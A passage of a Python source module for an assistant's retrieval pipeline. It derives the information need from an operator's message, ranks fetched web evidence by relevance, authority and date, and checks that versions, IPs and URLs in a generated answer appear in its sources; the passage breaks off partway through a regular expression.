"""§17.1027 — the evidence layer: information need → ranked evidence → verified answer.

Why this module exists. Between §17.1018 and §17.1026 the same subsystem was
patched thirteen times in two days, each patch improving ONE input to ONE
retrieval path (the hint, the query, the prompt order, a phrase table), and
each verified on the component just edited. The live log for the day after
shows what all of that left untouched — the fix path's research queries,
verbatim::

    assist_fix_research queries=['qm config 106', 'qm config 106']
    assist_fix_research queries=['pct exec 111 -- ls -la /opt', ...]
    assist_fix_research queries=['tailscale ip -4', ...]
    assist_fix_research queries=['no changes', 'no changes']

The engine searched the open web for the command line the operator had just
typed. Nothing between the operator's message and the search engine asked the
only question that matters: *what does this turn actually need to know?* And
nothing between the model's answer and the operator asked the second one:
*is what it just said supported by anything it was given?*

Three stages, shared by every path that answers an operator:

1. **Need** — `derive_need` classifies the operator's text deterministically
   (a pasted command line is not a question; an error line is; when there is
   neither, the step's recorded OPEN item is the thing to research; when there
   is nothing at all, the honest answer is "no research", not a junk query)
   and `finalize_query` enforces the operator's named hardware and the goal's
   own terms into whatever query an LLM generator produced.
2. **Evidence** — `rank_evidence` scores every retrieved source against the
   need (a fetched page that shares no term with the question is dropped, the
   way §17.729 already drops such SNIPPETS) and orders the rest by relevance,
   then by publication date, newest first. Dates ride on each source from the
   search engine or the page's own metadata, so "the most up-to-date answer"
   is something the prompt can actually express.
3. **Verification** — `verify_answer` checks the produced answer AGAINST its
   own grounding: every version number, IP address, external URL and
   non-standard port it states must appear in a source, a fact, a note or the
   operator's own words; every `[n]` citation is judged against the source it
   cites (§17.798's scorer, which had only ever run on the topic-research
   summary). A failing answer is regenerated ONCE with the exact unsupported
   values named; if it still fails, the unsupported values are listed under a
   visible warning rather than handed over as fact.

The house rule applies throughout: prompts are guidance, this is enforcement.
Nothing in this module names a technology — the §17.1025/1026 gates scan it.
"""
from __future__ import annotations

import logging
import re
from dataclasses import dataclass, field
from typing import Awaitable, Callable, Optional

from app.config import settings

logger = logging.getLogger("scaffold")


# ───────────────────────────────────────────── Stage 1: the information need

# A line the operator TYPED at a shell, as opposed to what the shell printed.
# `user@host:path$ cmd`, `[user@host dir]# cmd`, `PS C:\> cmd`, or a bare `$ cmd`.
_PROMPT_LINE_RE = re.compile(
    r"^\s*(?:\[?[\w.-]+@[\w.-][^$#>\n]*(?:\n\s*)?[$#>]|PS\s+[A-Z]:\\[^>\n]*>|\$)\s")

# A heredoc opener on a command line: the body that follows is FILE CONTENT the
# operator pasted, not shell output, and must not be mined for symptoms.
_HEREDOC_RE = re.compile(r"<<-?\s*['\"]?(\w+)['\"]?")

# Language-level: how a person opens a request for help. No technology here.
_QUESTION_LEAD_RE = re.compile(
    r"^\s*(?:how|what|where|why|which|when|who|can|could|should|would|will|"
    r"is|are|does|do|did|has|have|am|may|might|explain|help|walk|show|tell|"
    r"please|any\s+idea|i\s+(?:need|want|would\s+like|am\s+trying|am\s+not\s+"
    r"sure|can'?t|cannot|don'?t\s+(?:know|understand|see)))\b",
    re.IGNORECASE,
)

# The operator asked for the CURRENT state of something — the answer's date
# matters as much as its content.
_WANTS_LATEST_RE = re.compile(
    r"\b(?:latest|newest|current(?:ly)?|up[- ]to[- ]date|most\s+recent|"
    r"recent(?:ly)?|20\d\d)\b", re.IGNORECASE)

# Queries are held short — keyword engines degrade with length (§17.1023).
_QUERY_MAX_WORDS = 12


@dataclass
class Need:
    """What one operator turn needs from retrieval.

    ``kind``: ``question`` (they asked something), ``error`` (their paste
    carries a failure line), ``goal`` (no error and no question — research the
    step's recorded OPEN item), ``none`` (nothing a lookup could answer).
    """
    kind: str
    subject: str = ""
    query: str = ""
    hardware: list = field(default_factory=list)
    goal_terms: list = field(default_factory=list)
    wants_latest: bool = False
    reason: str = ""

    @property
    def researchable(self) -> bool:
        return self.kind != "none" and bool((self.query or self.subject).strip())


def split_paste(text: str) -> tuple[list[str], list[str]]:
    """Separate the lines the operator TYPED from the lines the machine PRINTED.

    Heredoc bodies are attributed to the command that opened them and dropped
    from both lists — a config file's contents are neither a command nor a
    symptom, and "error" is a common word in config files.
    """
    commands: list[str] = []
    output: list[str] = []
    terminator: Optional[str] = None
    for raw in (text or "").splitlines():
        line = raw.rstrip()
        # §17.1446 — the engine's own runner-record header ("[local-runner] ran the walkthrough's read-only
        # look-up … not in a sandbox") is neither typed nor printed by the target; read as output, its
        # wording was the "symptom" and the search query (live ADD4, turn 3147).
        if line.lstrip().startswith("[local-runner]"):
            continue
        if terminator is not None:
            if line.strip() == terminator:
                terminator = None
            continue
        if not line.strip():
            continue
        if _PROMPT_LINE_RE.match(line + " "):
            commands.append(line)
            m = _HEREDOC_RE.search(line)
            if m:
                terminator = m.group(1)
            continue
        output.append(line)
    return commands, output


def _is_paste(commands: list[str], output: list[str]) -> bool:
    """The ONE rule for "this turn is pasted terminal output, not prose": a typed
    command line, or more printed lines than a person writes in a message."""
    return bool(commands) or len(output) > 4


def is_pasted_output(text: str) -> bool:
    """§17.2269 — the operator's turn is a terminal/log paste (or a local-runner
    record, whose `$ cmd` lines are commands). Same rule `derive_need` uses."""
    return _is_paste(*split_paste(text))


def symptom_lines(text: str, limit: int = 3, width: int = 160) -> list[str]:
    """§17.2269 — up to ``limit`` distinct PRINTED lines of a paste that read as a
    failure (the fix path's symptom vocabulary), prompt prefixes and volatile
    tokens (timestamps, PIDs) removed, each cut to ``width`` chars."""
    from app.modules.assist_guide import _SHELL_PROMPT_PREFIX_RE, _SYMPTOM_LINE_RE, _VOLATILE_TOKEN_RE
    out: list[str] = []
    for ln in split_paste(text)[1]:
        if not re.search(_SYMPTOM_LINE_RE, ln, re.IGNORECASE):
            continue
        t = " ".join(_VOLATILE_TOKEN_RE.sub(" ", _SHELL_PROMPT_PREFIX_RE.sub("", ln)).split())[:width]
        if t and t.lower() not in {o.lower() for o in out}:
            out.append(t)
        if len(out) >= limit:
            break
    return out


def recap_open_lines(step_recap: Optional[str]) -> list[str]:
    """The OPEN bullets of a step recap (§17.738 shape), then GOAL as fallback.

    DONE is excluded on purpose: finished work is not something to research.
    """
    if not (step_recap or "").strip():
        return []
    buckets: dict[str, list[str]] = {"OPEN": [], "GOAL": []}
    cur: Optional[str] = None
    for ln in step_recap.splitlines():
        st = ln.strip()
        if not st:
            continue
        head = st.split(":", 1)[0].strip().upper()
        if head in ("GOAL", "OPEN", "DONE", "CONSTRAINTS", "NEXT", "CONTEXT"):
            cur = head if head in buckets else None
            st = st.split(":", 1)[1].strip() if ":" in st else ""
            if not st:
                continue
        if cur:
            item = st.lstrip("-•* ").strip()
            # §17.2269 — "OPEN: none." means nothing is open (same rule as _recap_goal_terms)
            if item and item.rstrip(".").strip().lower() not in ("none", "n/a", "nothing"):
                buckets[cur].append(item)
    return buckets["OPEN"] + buckets["GOAL"]


# §17.1446 — an OPEN line often joins what is still missing to what is in the way: "No port-forward rules
# saved yet; router app still shows no IP for bc:24:11:ac:c9:06 and won't allow a reservation". The search
# is for the obstacle; the missing result is the step's own goal and already in every other query.
_OBSTACLE_RE = re.compile(
    r"\b(?:won'?t|can'?t|cannot|couldn'?t|doesn'?t|does not|isn'?t|refus\w*|fail\w*|error\w*|unable|"
    r"denied|reject\w*|disabled|gr[ae]yed|blocked|times? out|timed out|not allow\w*|no longer)\b", re.I)


def blocker_clause(line: str) -> str:
    """The clause of a multi-clause OPEN line that names an obstacle, else the line."""
    parts = [p.strip() for p in re.split(r"\s*;\s*|\.\s+(?=[A-Z])", line or "") if p.strip()]
    if len(parts) < 2:
        return (line or "").strip()
    hits = [p for p in parts if _OBSTACLE_RE.search(p)]
    return hits[0] if hits else parts[0]


def _symptom_line(output_lines: list[str]) -> str:
    """The first PRINTED line that reads as a failure. Uses the fix path's own
    symptom vocabulary so the two cannot disagree about what an error is."""
    from app.modules.assist_guide import _SYMPTOM_LINE_RE
    for ln in output_lines:
        if re.search(_SYMPTOM_LINE_RE, ln, re.IGNORECASE):
            return ln.strip()
    return ""


def _keywords(text: str, limit: int) -> list[str]:
    from app.modules.assist_research_lib import _goal_keywords
    return _goal_keywords(text, limit=limit)


def _cap(q: str) -> str:
    # §17.1446 — overlapping phrases repeat their shared word ("port-forward rules" + "rules saved" →
    # "port-forward rules rules saved", live ADD4); a word says the same thing once.
    seen: set[str] = set()
    words = [w for w in (q or "").split() if not (w.lower() in seen or seen.add(w.lower()))]
    return " ".join(words[:_QUERY_MAX_WORDS])


def _lines_about(text: str, block: Optional[str]) -> list[str]:
    """The lines of a multi-line block that are about ``text``: a line
    qualifies through a shared content word that DISCRIMINATES among the
    block's lines (appears in fewer than half of them). "container" in two of
    three OPEN lines picks nothing out; "reserve" in one of three does."""
    from app.modules.assist_research_lib import _GOAL_STOPWORDS
    lines = [ln for ln in (block or "").splitlines() if ln.strip()]
    if not lines:
        return []

    def _words(t: str) -> set[str]:
        return {w for w in re.findall(r"[a-z][a-z0-9-]{3,}", t.lower()) if w not in _GOAL_STOPWORDS}
    qwords = _words(text)
    per_line = [_words(ln) for ln in lines]
    freq: dict[str, int] = {}
    for ws in per_line:
        for w in ws:
            freq[w] = freq.get(w, 0) + 1
    # §17.1174 — `<` made this return NOTHING for a block of exactly two lines:
    # half == 1.0, a word in one line has freq == 1, and 1 < 1.0 is False. So
    # the §17.1022/1086 "aim the search at the step's open item" behaviour was
    # silently off for every step whose recap had two OPEN bullets — the
    # commonest count after one. The `len(lines) == 1` escape hatch below is
    # the same boundary, patched at the wrong end.
    half = max(1, len(lines) / 2)
    out = []
    for ln, ws in zip(lines, per_line, strict=True):
        shared = qwords & ws
        if any(freq[w] <= half or len(lines) == 1 for w in shared):
            out.append(ln)
    return out


def _shares_words(text: str, other: Optional[str], n: int) -> bool:
    """True when two texts share at least ``n`` content words (≥5 chars, not stopwords)."""
    if not (text or "").strip() or not (other or "").strip():
        return False
    from app.modules.assist_research_lib import _GOAL_STOPWORDS

    def _words(t: str) -> set[str]:
        return {w for w in re.findall(r"[a-z][a-z0-9-]{4,}", t.lower()) if w not in _GOAL_STOPWORDS}
    return len(_words(text) & _words(other)) >= n


def _shares_a_word(text: str, other: Optional[str]) -> bool:
    """True when two texts share a content word (≥4 chars, not a stopword)."""
    if not (text or "").strip() or not (other or "").strip():
        return False
    from app.modules.assist_research_lib import _GOAL_STOPWORDS

    def _words(t: str) -> set[str]:
        return {w for w in re.findall(r"[a-z][a-z0-9-]{3,}", t.lower())
                if w not in _GOAL_STOPWORDS}
    return bool(_words(text) & _words(other))


def derive_need(
    text: str,
    *,
    title: str = "",
    step_recap: Optional[str] = None,
    operator_notes: Optional[list] = None,
    goal_terms: Optional[str] = None,
    assume_question: bool = False,
) -> Need:
    """Classify one operator turn into the thing retrieval should look up.

    Deterministic, in priority order:

    1. a PRINTED line that reads as a failure → ``error``; the query is the
       fix path's symptom query (§17.882/909/1020), fed only the printed lines
       so a prompt prefix or a typed command can never become the query;
    2. prose that opens like a request (or ``assume_question``, for the ask
       path, where routing has already decided it is one) → ``question``;
    3. otherwise the step's recorded OPEN item (or the caller's ``goal_terms``)
       → ``goal``: the paste is context; the live blocker is the subject;
    4. otherwise ``none`` — a successful command's output with no open item is
       not a research question, and searching it is worse than not searching.
    """
    raw = (text or "").strip()
    commands, output = split_paste(raw)
    from app.modules.assist_render import hardware_for_text
    hardware = list(hardware_for_text(f"{title} {raw}", operator_notes))

    symptom = _symptom_line(output)
    if symptom:
        from app.modules.assist_guide import _error_focus_query
        q = _error_focus_query(title, "\n".join(output), operator_notes)
        return Need(
            kind="error", subject=symptom, query=_cap(q), hardware=hardware,
            goal_terms=_keywords(symptom, 4),
            wants_latest=bool(_WANTS_LATEST_RE.search(symptom)),
            reason="printed line reads as a failure",
        )

    is_prose = not _is_paste(commands, output)
    if assume_question or (is_prose and raw and (
            raw.endswith("?") or _QUESTION_LEAD_RE.match(raw))):
        # The step's OPEN item aims the search (§17.1022) ONLY when the
        # question is about it. Measured live: a router question asked while
        # the step's open item had moved on to a backend service got
        # "control-panel backend attempted start" appended to its query. Same
        # rule as the hardware: a term earns its place by sharing a
        # distinctive word with the operator's text.
        # §17.1086 — only the OPEN lines that share a word with the question
        # supply terms. A multi-line OPEN block ("control-panel HTTP 404; caddy
        # internal check 000; router cannot reserve the container's IP") shared
        # ONE word with a router question and handed over all three services'
        # words; now the router lines alone do.
        _lines = _lines_about(raw, goal_terms)
        terms = _keywords("\n".join(_lines), 4) if _lines else []
        # §17.1086 — speaker framing is not a search term on this path either
        _raw_q = " ".join(t for t in raw.replace("'", " ").split()
                          if t.strip(".,;:!?\"").lower() not in _QUESTION_TERM_STOP | _FRAMING_STOP)
        q = " ".join(hardware + _keywords(_raw_q, 6) + [t for t in terms if t not in raw.lower()])
        return Need(
            kind="question", subject=raw, query=_cap(q), hardware=hardware,
            goal_terms=terms,
            wants_latest=bool(_WANTS_LATEST_RE.search(raw)),
            reason="operator asked",
        )

    open_items = recap_open_lines(step_recap)
    if not open_items and (goal_terms or "").strip():
        open_items = [goal_terms.strip()]
    if open_items:
        subject = blocker_clause(open_items[0])
        # The OPEN line names the live blocker; the hardware only earns a place
        # when the blocker is about that device (same rule as every other query).
        hw = list(hardware_for_text(f"{title} {subject}", operator_notes))
        terms = _keywords(subject, 6)
        return Need(
            kind="goal", subject=subject, query=_cap(" ".join(hw + terms)),
            hardware=hw, goal_terms=terms,
            wants_latest=bool(_WANTS_LATEST_RE.search(subject)),
            reason="no error and no question; researching the step's open item",
        )

    return Need(
        kind="none", hardware=hardware,
        reason=("paste carries no failure line, no question, and the step "
                "records no open item" if commands or output
                else "empty message"),
    )


_CLASS_LOCAL_RE = re.compile(
    r"https?://\S+|\b[a-z0-9-]+(?:\.[a-z0-9-]+)+\b|\b\d{1,3}(?:\.\d{1,3}){3}(?:/\d{1,2})?\b|"
    r"\b(?:CT|LXC|VM|container|vmid)\s*\d{2,5}\b|\b\d{2,5}\b|\b(?:[0-9a-f]{2}:){2,5}[0-9a-f]{2}\b",
    re.IGNORECASE)


def _vendor_words(note: str) -> list[str]:
    """Capitalised words adjacent to a model token or a hardware noun."""
    from app.modules.assist_render import _HARDWARE_NOUN_RE, _MODEL_TOKEN_RE
    toks = [t.strip(".,;:()[]") for t in note.split()]
    out: list[str] = []
    for i, t in enumerate(toks):
        if not (t[:1].isupper() and t[1:].islower() and t.isalpha() and len(t) > 3) or _MODEL_TOKEN_RE.fullmatch(t):
            continue
        neigh = [x for x in toks[max(0, i - 1): i + 2] if x != t]
        if any(_MODEL_TOKEN_RE.fullmatch(x) or _HARDWARE_NOUN_RE.fullmatch(x.lower()) for x in neigh):
            if t not in out:
                out.append(t)
    return out


_PROPER_RE = re.compile(r"\b([A-Z][a-zA-Z]{3,}(?:\s+[A-Z][a-zA-Z]{2,})?)\b")
_SENTENCE_START_RE = re.compile(r"(?:^|[.!?]\s+)$")


def dominant_products(environment: dict | None, *, limit: int = 2) -> list[str]:
    """§17.1088 — the product / vendor names the SESSION is about, read from
    its own facts and pins: proper nouns (capitalised, not sentence-initial)
    that recur. A hardware job names its router in a note; a business job
    names its SaaS in six facts and no note — the class query needs the name
    either way, and nothing here lists products."""
    from app.modules.assist_render import _MODEL_TOKEN_RE
    env = environment or {}
    texts = [str(f) for f in (env.get("facts") or [])]
    texts += [f"{k} {v}" for k, v in (env.get("substitutions") or {}).items()]
    counts: dict[str, int] = {}
    mid: dict[str, int] = {}          # seen NOT at a sentence start at least once → a name, not a capitalised first word
    for t in texts:
        seen_here: set[str] = set()
        for m in _PROPER_RE.finditer(t):
            name = m.group(1)
            if _MODEL_TOKEN_RE.fullmatch(name.replace(" ", "")) or name.lower() in _GENERIC_PROPER:
                continue
            if not _SENTENCE_START_RE.search(t[:m.start()]):
                mid[name] = mid.get(name, 0) + 1
            if name not in seen_here:
                seen_here.add(name)
                counts[name] = counts.get(name, 0) + 1
    ranked = sorted(counts.items(), key=lambda kv: (-kv[1], -len(kv[0])))
    out: list[str] = []
    for name, n in ranked:
        if n < 2:
            break
        if not mid.get(name):
            continue
        if any(name.lower() in o.lower() or o.lower() in name.lower() for o in out):
            continue
        out.append(name)
        if len(out) >= limit:
            break
    return out


# words that are capitalised in facts without naming a product (the class of
# sentence-frame words; a product name never appears here)
_GENERIC_PROPER = frozenset({"the", "operator", "internet", "connected", "status", "yes", "none",
                             "true", "false", "not", "step", "next", "done", "open", "goal", "note", "notes"})


def class_query(need: Need, text: str, *, operator_notes: Optional[list] = None,
                local_names: Optional[list] = None, products: Optional[list] = None) -> str:
    """§17.1086 — the PROBLEM-CLASS query: the same question with everything
    that is only true of THIS operator removed — model numbers, ids, IPs,
    hostnames, MACs — and the vendor word kept.

    The specific query is right for a manual and wrong for a forum. Live:
    "SAX1V1K ES2251 Proxmox LXC static IP port forwarding" fetched a manual
    behind a 403 and a dictionary page, while hundreds of threads titled
    "Spectrum app port forwarding device not listed" held the answer (the app
    only lists DHCP clients; a static device must lease first). Both queries
    run; the evidence ranker keeps what is relevant. Vocabulary-free: vendor
    words are the capitalised tokens in the operator's own hardware notes,
    model numbers the tokens `_MODEL_TOKEN_RE` matches — nothing here names a
    product."""
    from app.modules.assist_render import _HARDWARE_NOUN_RE, _MODEL_TOKEN_RE
    base = " ".join((text or "").split())
    if not base:
        return ""
    vendors: list[str] = []
    for n in (operator_notes or []):
        note = (n.get("text") if isinstance(n, dict) else str(n)) or ""
        if not _HARDWARE_NOUN_RE.search(note):
            continue
        # a vendor is the capitalised word that stands NEXT TO a model number or
        # a hardware noun in the note ("Spectrum SAX1V1K", "Spectrum router") —
        # the first cut took any capitalised word and produced "Decision VLAN".
        # The note earns its vendor when the question names it or shares a
        # distinctive word with the note (same rule as the models, §17.1020).
        if not (_shares_a_word(base, note) or any(v.lower() in base.lower() for v in _vendor_words(note))):
            continue
        for w2 in _vendor_words(note):
            if w2.lower() in base.lower() or _shares_a_word(base, note):
                if w2 not in vendors:
                    vendors.append(w2)
    cleaned = _CLASS_LOCAL_RE.sub(" ", base.replace("'", " "))
    # the operator's own machine names (from the system map) are local too
    for nm in sorted({str(n).lower() for n in (local_names or []) if str(n).strip()}, key=len, reverse=True):
        cleaned = re.sub(rf"\b{re.escape(nm)}\b", " ", cleaned, flags=re.IGNORECASE)
    # speaker framing ("you should research how to fix this", "I was able to")
    # is not a symptom; drop the question-word/verb class before extraction
    cleaned = " ".join(t for t in cleaned.split()
                       if not _MODEL_TOKEN_RE.fullmatch(t)
                       and t.strip(".,;:!?'\"").lower() not in _QUESTION_TERM_STOP | _FRAMING_STOP)
    # the session's dominant products join the vendors when the question does
    # not name one itself (a business job has no hardware note to supply it)
    for prod in (products or []):
        if prod.lower() not in base.lower() and not any(prod.lower() == v.lower() for v in vendors):
            vendors.append(prod)
    words = [w for w in _keywords(cleaned, 8)
             if not any(v.lower() in w.split() for v in vendors)]
    # phrases overlap their neighbours ("recurring invoices", "invoices option")
    # — a query is a bag of terms, so each word once
    toks: list[str] = []
    for w in vendors[:2] + words:
        for t in w.split():
            if t.lower() not in {x.lower() for x in toks}:
                toks.append(t)
    q = " ".join(toks)
    return _cap(q) if len(q.split()) >= 3 else ""


def finalize_query(need: Need, generated: Optional[str] = None,
                   *, node_key: str = "?") -> str:
    """ENFORCE the need into a query — the operator's hardware and the goal's
    terms are appended to whatever an LLM generator produced, then capped.

    A hint is a request the generator may decline (§17.1021: it dropped the
    model number three times). This is where the request becomes a rule.
    """
    base = (generated or "").strip() or need.query or need.subject
    if not base:
        return ""
    have = base.lower()
    hw_add = [m for m in need.hardware if m.lower() not in have]
    goal_add = [w for w in need.goal_terms if w.lower() not in have]
    if hw_add:
        logger.info("assist_web_query_hardware_enforced node_key=%s models=%s",
                    node_key, hw_add)
    if goal_add:
        logger.info("assist_web_query_goal_enforced node_key=%s terms=%s",
                    node_key, goal_add)
    return _cap(" ".join(hw_add + [base] + goal_add))


# ───────────────────────────────────────────── Stage 2: the evidence

_DATE_RE = re.compile(r"(\d{4})-(\d{2})-(\d{2})")


# §17.1036 — how authoritative a source is for a PRODUCT question. The
# research extractor already scores well-known hosts; on top of that, a URL
# whose host or path is documentation-shaped (docs., wiki., help., support.,
# /docs/, /documentation/, /manual/, /wiki/, /admin-guide/) counts as
# documentation. Language-level shapes, no product names.
_DOC_HOST_RE = re.compile(r"^(?:docs?|wiki|help|support|manual|kb)\.", re.IGNORECASE)
# §17.1037f — vendor SUPPORT articles are documentation too: live, the ISP's
# own `/support/internet/advanced-wifi-advanced-settings` page was fetched and
# the "no documentation retrieved" note still fired.
_DOC_PATH_RE = re.compile(
    r"/(?:docs?|documentation|manual|manuals|wiki|guide|admin-guide|reference|support|help|faq|kb|"
    r"knowledge-?base|user-guide)(?:/|$)", re.IGNORECASE)
_DOC_AUTHORITY = 0.85


def source_authority(url: str) -> float:
    if not url:
        return 0.0
    try:
        from app.modules.research_extractors import _score_source
        base = float(_score_source(url))
    except Exception:
        base = 0.5
    m = re.match(r"https?://([^/?#]+)([^?#]*)", url.lower())
    if m and (_DOC_HOST_RE.match(m.group(1)) or _DOC_PATH_RE.search(m.group(2) or "")):
        # §17.1037c — an encyclopedia's `/wiki/` path is not a product's
        # documentation; live it satisfied the authority test with a page
        # about the word "documentation" itself.
        if not m.group(1).endswith("wikipedia.org"):
            base = max(base, _DOC_AUTHORITY)
    return base


def max_source_authority(sources: list) -> float:
    best = 0.0
    for s in sources or []:
        if isinstance(s, dict) and s.get("kind") in ("web", "searxng") and s.get("url"):
            best = max(best, source_authority(s["url"]))
    return best


# The shapes of an interface instruction: language-level words about screens
# and controls, not any product's names.
_INTERFACE_RE = re.compile(
    r"\b(?:click|tap|tab|menu|button|checkbox|dialog|toggle|dropdown|sidebar|"
    r"screen|panel|wizard|setting|settings|option|options|field|enable|disable)\b",
    re.IGNORECASE)


def interface_specifics_present(answer: str) -> bool:
    return len(_INTERFACE_RE.findall(answer or "")) >= 3


# §17.1448 — the labels an answer tells the operator to look for: bold text and the steps of an `A → B → C`
# path. Live (ADD4 turn 3155): "Services → Router → Advanced Settings → Port Forwarding & IP Reservations →
# Add Port Assignment" came word for word from PureVPN and natchecker pages fetched that turn, yet the footer
# said the menu paths "come from general knowledge, not from a page fetched for this question" — only an
# OFFICIAL documentation host counted as a source.
_BOLD_LABEL_RE = re.compile(r"\*\*([^*\n]{3,60})\*\*")
_PATH_STEP_RE = re.compile(r"(?:^|→|->|>)\s*([A-Z][\w&/' -]{2,50}?)\s*(?=→|->|$|\.|,|\n)", re.M)


def interface_labels(answer: str) -> set[str]:
    labels = {m.strip(" :.").lower() for m in _BOLD_LABEL_RE.findall(answer or "")}
    for ln in (answer or "").splitlines():
        if "→" in ln or "->" in ln:
            labels |= {m.strip(" :.").lower() for m in _PATH_STEP_RE.findall(ln.replace("**", ""))}
    return {lb for lb in labels if len(lb) >= 4 and re.search(r"[a-z]", lb) and not re.search(r"\d{2,}", lb)}


def interface_path_hosts(answer: str, sources: list) -> list[str]:
    """Hosts of the fetched web pages that state at least two of the answer's interface labels."""
    labels = interface_labels(answer)
    if len(labels) < 2:
        return []
    hosts: list[str] = []
    for src in sources or []:
        if not (isinstance(src, dict) and src.get("kind") in ("web", "searxng") and src.get("url")):
            continue
        body = str(src.get("text") or src.get("content") or "").lower()
        if sum(1 for lb in labels if lb in body) >= 2:
            m = re.match(r"https?://(?:www\.)?([^/?#]+)", str(src["url"]).lower())
            if m and m.group(1) not in hosts:
                hosts.append(m.group(1))
    return hosts


def source_date_key(source: dict) -> int:
    """``YYYYMMDD`` as an int for sorting; 0 when the source carries no date."""
    m = _DATE_RE.search(str(source.get("date") or ""))
    if not m:
        return 0
    try:
        return int(m.group(1)) * 10000 + int(m.group(2)) * 100 + int(m.group(3))
    except ValueError:  # pragma: no cover
        return 0


def content_terms(need: Optional[Need]) -> set[str]:
    """The tokens a relevant source must share with the need. Phrases are split
    into their words; hardware models count; stopwords do not."""
    if need is None:
        return set()
    from app.modules.assist_research_lib import _GOAL_STOPWORDS, _goal_keywords
    out: set[str] = set()
    chunks = list(need.goal_terms) + [need.query]
    if need.kind == "question":
        # §17.1037c — a long question's own nouns are the relevance terms;
        # the query keeps six of them and the live UniFi question judged
        # relevance on "exact click current" while "port forward firewall"
        # were in the question and not in the set.
        chunks += _goal_keywords(need.subject, limit=12)
    for chunk in chunks:
        for tok in re.findall(r"[a-z0-9][a-z0-9-]{2,}", (chunk or "").lower()):
            if len(tok) >= 4 and tok not in _GOAL_STOPWORDS:
                out.add(tok)
    for m in need.hardware:
        out.add(m.lower())
    return out


def rank_evidence(sources: list[dict], need: Optional[Need] = None,
                  *, node_key: str = "?") -> list[dict]:
    """Drop off-topic sources, dedupe by URL, and order the rest by relevance
    to the need and then by date, newest first.

    Conservative like §17.729's snippet filter: with fewer than two content
    terms there is nothing to judge on and every source is kept. A source is
    dropped ONLY when it shares no term at all with the need — a fetched page
    can pass the snippet filter on its title and still be about something else.
    """
    terms = content_terms(need)
    kept: list[dict] = []
    seen_urls: set[str] = set()
    dropped = 0
    for s in sources or []:
        url = (s.get("url") or "").strip()
        if url and url in seen_urls:
            continue
        hay = set(re.findall(r"[a-z0-9][a-z0-9-]{2,}", (s.get("text") or "").lower()))
        overlap = len(terms & hay)
        if len(terms) >= 2 and overlap == 0:
            dropped += 1
            continue
        rel = (overlap / len(terms)) if terms else 0.0
        kept.append(dict(s, relevance=round(rel, 2)))
        if url:
            seen_urls.add(url)
    # §17.1036 — at equal relevance, official documentation outranks a forum
    # thread, and only then does recency decide.
    for s in kept:
        s["authority"] = round(source_authority(s.get("url") or ""), 2) if s.get("url") else 0.0
    kept.sort(key=lambda s: (-round(s["relevance"], 1), -s["authority"], -source_date_key(s)))
    if dropped:
        logger.info("assist_evidence_dropped_offtopic node_key=%s dropped=%d kept=%d",
                    node_key, dropped, len(kept))
    return kept


# ───────────────────────────────────────────── Stage 3: the verified answer

_URL_RE = re.compile(r"https?://[^\s\"'`<>\)\]]+")
_IPV4_RE = re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}\b")
# Two-or-more dots (1.2.3), or a two-digit minor (22.04) — the shapes a release
# number takes. A single-dot decimal like 8.2 is too ambiguous to police.
# §17.1175 — the two-digit-minor arm also matched MONEY and PERCENTAGES.
# Measured: "the plan costs $49.99 per month" -> ['49.99'], "95.50 percent" ->
# ['95.50']. Those became {"kind": "version"} and were reported to the operator
# as "⚠️ Unverified specifics"; worse, `plan_reconcile.values_in` reuses this
# extractor, so a failing paste and a fix reply containing different NN.NN
# numbers yielded a correction that was regex-substituted into EVERY pending
# step's task text. This module is deliberately domain-general ("a business job
# names its SaaS in six facts") and pricing is exactly what such a job states.
# So the two-digit-minor arm now requires that it NOT be money or a percentage.
# §17.3900 — and a bare `0.NN` is a decimal, not a release: live (62bcf026 T15) the benchmark's cut-offs `0.05`,
# `0.10`, `0.25` were "From the plan, not yet confirmed on your system … (version)". Of 541 `0.NN` matches in the
# stored text outputs, the releases were all PINNED (`uvicorn==0.54`, `tld>=0.13`, `version 0.33`, `uvicorn-0.54`)
# and the rest scores, thresholds, progress and p-values. So `0.NN` is a version only where it is pinned.
# §17.3920 — nor is a two-part number that is a MEASUREMENT: live (62bcf026 T13/T16 reruns) `1.00` in a score list
# "0.00/0.00/0.00/1.00" and "scored D at 1.00", and `1.12` in "1.12 km/s". Over the 886 two-part values in the stored
# text outputs the non-releases were a value with a unit (`7.75 GB`, `3.03 GiB`, `56.99 W`, `15.16 seconds`), an item of
# a slash list, or a value "at" something; the releases follow a name or a pin (`Ubuntu 22.04`, `grimp>=3.17`).
# §17.3940 — the list spaced or not: live (62bcf026 T13 rerun) "0.00 / 0.00 / 0.00 / 1.00" kept `1.00` a "version".
# The cost, as for the unspaced form: a later item of a slash list of releases ("20.04 / 22.04") is not read; no stored
# step output has one.
_UNIT = (r"(?:[KMGTP]i?B|[kKMG]?bps|kB|bytes?|it/s|[kmμn]?s|sec(?:ond)?s?|min(?:ute)?s?|h(?:ou)?rs?|days?|"
         r"[kmc]?m(?:/s)?|km/h|mph|[kM]?W|[kM]?Wh|[mk]?V|[mk]?A|[kMG]?Hz|°[CF]?|[kmμ]?g|kg/m³|J|N|Pa|kPa|K)")
# §17.4060 — nor a two-digit value right after a score word or a JSON key: live (62bcf026 T13, 2026-12-28) "the one
# qwen3:4b rated 1.00" stood in the step's footer as "`1.00` (version)"; over the stored model-written steps the arm's
# nine hits were sshpass 1.10, libc 2.35, Ubuntu 22.04 (kept) and `"elapsed_s":8.79` and that 1.00 (not versions).
_VERSION_RE = re.compile(
    r"\b\d{1,4}(?:\.\d{1,4}){2,}\b"
    r"|(?<![$£€%\d.])(?<!\d/)(?<!\d/\s)(?<!\d\s/)(?<!\d\s/\s)(?<!\bat\s)"
    r"(?<!rated\s)(?<!scored\s)(?<!score\s)(?<!scores\s)(?<!\":)(?<!\":\s)\b(?!0\.)\d{1,2}\.\d{2}\b"
    r"(?!\s*(?:%|percent|per\s+cent|/|per\b|" + _UNIT + r"(?![\w/])))")
# §17.3920 — a fenced block of SOURCE CODE inside a text step (the final package carries the program files) is read as
# code (§17.1995): `_cand("B", 1.12, "km/s")` is a literal. Shell, YAML and unlabelled fences stay prose: a runbook's
# `python:3.12-slim` is a claim.
_SOURCE_FENCE_RE = re.compile(
    r"(?ms)^[ \t]*```(?:python|py|javascript|js|typescript|ts|jsx|tsx|java|go|rust|rs|c|cpp|c\+\+|csharp|cs|ruby|rb|"
    r"php|kotlin|swift|scala)[ \t]*\n.*?^[ \t]*```")
# §17.3970 — a bare `<`/`>` pins only when a package name is attached (`jiter<0.15`; not `p<0.05`), and a value with a unit is a
# measurement (`<0.01 s`): live (62bcf026 T15, 2026-12-28) "~25 MB, <0.01 s" was "`0.01` (version)".
_PINNED_ZERO_RE = re.compile(
